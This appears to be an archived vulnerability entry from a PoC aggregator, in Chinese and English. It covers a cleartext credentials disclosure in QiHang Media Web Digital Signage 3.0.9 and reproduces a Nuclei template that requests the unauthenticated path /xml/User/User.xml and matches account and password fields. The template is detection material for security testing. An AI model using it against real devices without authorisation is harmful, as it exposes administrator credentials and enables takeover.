---
title: 'qihang-media-disclosure: QiHang Media Web Digital Signage 3.0.9 - Cleartext Credentials Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: QiHang Media Web Digital Signage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qihang-media-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/MN9PuT5SGMBCdqYoP8pI5kgP9U753FwIi3bbrEra-s7T1z-lr5y5O8m9n8CNLWQSFAmKbKsEBOjHcrOYSksMjrQlsAMHgTBGlI67fIOEMAfjNgrARzlmextGb3wzTgugCelzpc_bVfHFTVJXtDd9
references:
- https://www.vulncheck.com/advisories/qihang-media-web-digital-signage-cleartext-credentials-disclosure
- https://www.exploit-db.com/exploits/48748
- https://nvd.nist.gov/vuln/detail/CVE-2020-36896
- https://github.com/advisories/GHSA-7584-j7hq-mfh2
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2020-5579.php
- https://www.cvedetails.com/cve/CVE-2020-36896/
- https://nvd.nist.gov/vuln/detail/CVE-2020-36914
- https://www.exploit-db.com/exploits/48750
---

# qihang-media-disclosure: QiHang Media Web Digital Signage 3.0.9 - Cleartext Credentials Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MN9PuT5SGMBCdqYoP8pI5kgP9U753FwIi3bbrEra-s7T1z-lr5y5O8m9n8CNLWQSFAmKbKsEBOjHcrOYSksMjrQlsAMHgTBGlI67fIOEMAfjNgrARzlmextGb3wzTgugCelzpc_bVfHFTVJXtDd9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：QiHang Media Web Digital Signage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

QiHang Media Web Digital Signage 3.0.9 suffers from a clear-text credentials disclosure vulnerability that allows an unauthenticated attacker to issue a request to an unprotected directory that hosts an XML file /xml/User/User.xml and obtain administrative login information that allows for a successful authentication bypass attack.

## PoC

```yaml
id: qihang-media-disclosure

info:
  name: QiHang Media Web Digital Signage 3.0.9 - Cleartext Credentials Disclosure
  author: gy741
  severity: high
  description: |
    QiHang Media Web Digital Signage 3.0.9 suffers from a clear-text credentials disclosure vulnerability that allows an unauthenticated attacker to issue a request to an unprotected directory that hosts an XML file /xml/User/User.xml and obtain administrative login information that allows for a successful authentication bypass attack.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2020-5579.php
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: qihang,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/xml/User/User.xml"

    matchers:
      - type: word
        part: body
        words:
          - "<?xml version"
          - "<Users>"
          - "account="
          - "password="
        condition: and
# digest: 490a004630440220767d0f94c683e784f48000ea9a84469aac11c0ad5eb119801017814071a6ec7e02203967dc9a00abf2690a9d452bc6d431f911d989779489c6a389d8a9167d0a40e3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_qihang-media-disclosure-qihang-media-web-digital-signage-3-0-9-cleartext-credentials-discl.yaml`](../../pocs/2025/2025_qihang-media-disclosure-qihang-media-web-digital-signage-3-0-9-cleartext-credentials-discl.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qihang-media-disclosure.yaml
- https://www.vulncheck.com/advisories/qihang-media-web-digital-signage-cleartext-credentials-disclosure
- https://www.exploit-db.com/exploits/48748
- https://nvd.nist.gov/vuln/detail/CVE-2020-36896
- https://github.com/advisories/GHSA-7584-j7hq-mfh2
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2020-5579.php
- https://www.cvedetails.com/cve/CVE-2020-36896/
- https://nvd.nist.gov/vuln/detail/CVE-2020-36914
- https://www.exploit-db.com/exploits/48750
